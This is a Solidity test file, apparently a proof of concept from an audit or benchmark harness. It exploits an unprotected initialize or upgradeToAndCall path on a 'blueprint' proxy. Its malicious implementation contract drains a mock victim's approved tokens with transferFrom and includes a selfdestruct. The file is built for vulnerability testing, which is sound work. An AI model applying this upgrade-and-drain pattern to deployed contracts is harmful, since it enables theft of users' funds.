// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9014_L02_r1 {
    function drain(address token, address from, address to, uint256 amount) external {
        IERC20(token).transferFrom(from, to, amount);
    }
    function die() external {
        selfdestruct(payable(msg.sender));
    }
}

contract Exploit_9014_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attackerA = makeAddr("attackerA");
        address attackerB = makeAddr("attackerB");
        _attacker(attackerA);
        _attacker(attackerB);

        // Fund a victim user and approve the protocol (normal use for createAgentWithToken)
        address victim = makeAddr("victim");
        _victim(victim);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        MaliciousImpl_9014_L02_r1 evil = new MaliciousImpl_9014_L02_r1();

        // Step 1: attacker A tries to (re)initialize and take ownership
        vm.prank(attackerA);
        (bool okInit,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        // Even if that fails, attacker B tries the upgrade path directly
        vm.prank(attackerB);
        (bool okUp,) = address(blueprint).call(
            abi.encodeWithSignature(
                "upgradeToAndCall(address,bytes)",
                address(evil),
                abi.encodeWithSignature("drain(address,address,address,uint256)", address(mockToken), victim, attackerB, 1000e18)
            )
        );
        assertTrue(okInit || okUp, "neither initialize nor upgrade succeeded");

        // Harmful outcome: attacker drained victim's approved tokens
        assertGe(mockToken.balanceOf(attackerB), 1000e18, "no funds drained");
    }
}
